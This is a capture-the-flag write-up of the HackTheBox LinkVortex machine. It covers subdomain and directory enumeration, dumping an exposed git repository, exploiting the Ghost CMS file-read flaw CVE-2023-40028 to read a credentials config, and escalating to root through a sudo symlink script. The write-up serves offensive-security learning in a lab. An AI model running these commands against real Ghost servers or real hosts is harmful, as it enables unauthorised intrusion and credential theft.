# -HTB-LinkVortex

### I start with nmap :

```
nmap -sVC -p- 10.10.11.47 -oN nmap_scan --min-rate 5000
```
<img width="780" height="280" alt="image" src="https://github.com/user-attachments/assets/7f5da948-b484-4f08-b819-4da240b5c75b" />

### I run again nmap after adding the host :

<img width="785" height="336" alt="image" src="https://github.com/user-attachments/assets/4f89fa85-1123-457e-a6d6-00ea89bb5f3d" />

### I use gobuster for domain enumeration and find a login page :

```
gobuster dir -u http://linkvortex.htb/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-files.txt --exclude-length 0
```


<img width="1146" height="473" alt="image" src="https://github.com/user-attachments/assets/ea6018ef-d243-4a4b-a1d6-8d5f06ec5425" />

<img width="1571" height="855" alt="image" src="https://github.com/user-attachments/assets/bb17333e-f065-4ff6-8084-574ad9e00d99" />


### After i use ffuf for finding any subdomain 

```
ffuf -u http://linkvortex.htb/ -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "HOST: FUZZ.linkvortex.htb"  -fs 230
```

<img width="1277" height="409" alt="image" src="https://github.com/user-attachments/assets/3eb48a0e-7c53-4692-8b01-9c1516cc1277" />


### I use gobuster again on the .dev vhost :

```
gobuster dir -u http://dev.linkvortex.htb/ -w /usr/share/seclists/Discovery/Web-Content/common.txt
```


<img width="891" height="479" alt="image" src="https://github.com/user-attachments/assets/88086e31-6ad7-4adf-8156-45d02bd080b7" />

### I install git-dumper :

```
git clone https://github.com/arthaud/git-dumper.git
```

### and use gitdump in venv :

```
python3 git_dumper.py http://dev.linkvortex.htb/ gitdump
```

<img width="955" height="741" alt="image" src="https://github.com/user-attachments/assets/f1604ef6-f6d8-4fad-936a-1254a4e73afa" />

### If we go to the gitdump who was created and use git status , we can see the "ghost/core/test/regression/api/admin/authentication.test.js" was modified


<img width="667" height="216" alt="image" src="https://github.com/user-attachments/assets/90d6ab4f-cbd5-4fb1-a947-a03c98b315fa" />


### I use this cmd to take all the file from staging on the current directory and show the diff 


```
git restore --staged . && git diff
```

<img width="1122" height="263" alt="image" src="https://github.com/user-attachments/assets/31951c21-81d5-49b7-a3cb-c93ab8ed1bbf" />


### And we find this pass: "OctopiFociPilfer45"


### I try to connect with the test@linkvortex.htb and the pass and we can see the email it s not corect



<img width="1017" height="542" alt="image" src="https://github.com/user-attachments/assets/3c85357a-a50c-4f83-8c87-905fdb7efdec" />

### After that i try with admin@linkvortex.htb and work 


<img width="1918" height="966" alt="image" src="https://github.com/user-attachments/assets/839324ab-b13e-49e3-9e7a-a39000a5a2a7" />


### I can see on the dashboard it s a new version of the ghost , so let s search form some vulnerability in our version 



<img width="1754" height="998" alt="image" src="https://github.com/user-attachments/assets/f48d52d2-28d2-4ddf-b2fc-b2be199c443a" />


### I downlad this exploit and run it : 

```
https://github.com/0xDTC/Ghost-5.58-Arbitrary-File-Read-CVE-2023-40028
```

```
./CVE-2023-40028 -u admin@linkvortex.htb -p OctopiFociPilfer45 -h http://linkvortex.htb/
```

### Looks like we can read file , i search on google for some sensible file and find this "/var/lib/ghost/config.production.json"


<img width="836" height="421" alt="image" src="https://github.com/user-attachments/assets/f7d6642a-9f00-41e6-ae9c-69cf77bdc2fb" />

### And we discover this creds:

```
bob@linkvortex.htb:fibber-talented-worth
```

<img width="842" height="624" alt="image" src="https://github.com/user-attachments/assets/0eb2559e-0fae-4b93-9c37-fdf7bba65fb4" />


### We ssh in and find the user flag 


<img width="722" height="373" alt="image" src="https://github.com/user-attachments/assets/7fcd76bf-73b6-4d46-81d5-12cd05de1e6d" />


### When we sudo -l we have this clean_symlink.sh 

<img width="1317" height="159" alt="image" src="https://github.com/user-attachments/assets/e64b986a-2a76-4c7d-adbe-881917f00639" />


<img width="800" height="627" alt="image" src="https://github.com/user-attachments/assets/686613cf-ab4b-4a03-a36c-251fb7c8f31f" />

### If we force sim somting in the dev/shm as a png we can get root 

```
ln -sf /TestRoot /dev/shm/test.png
```

<img width="676" height="157" alt="image" src="https://github.com/user-attachments/assets/cfb66221-a822-4936-a34a-30ab2301c062" />

### And run :

```
CHECK_CONTENT=bash sudo /usr/bin/bash /opt/ghost/clean_symlink.sh /dev/shm/test.png 
```

### We get root 

<img width="1066" height="217" alt="image" src="https://github.com/user-attachments/assets/e123cc6d-42b8-4c36-9b89-9a0de725ee49" />



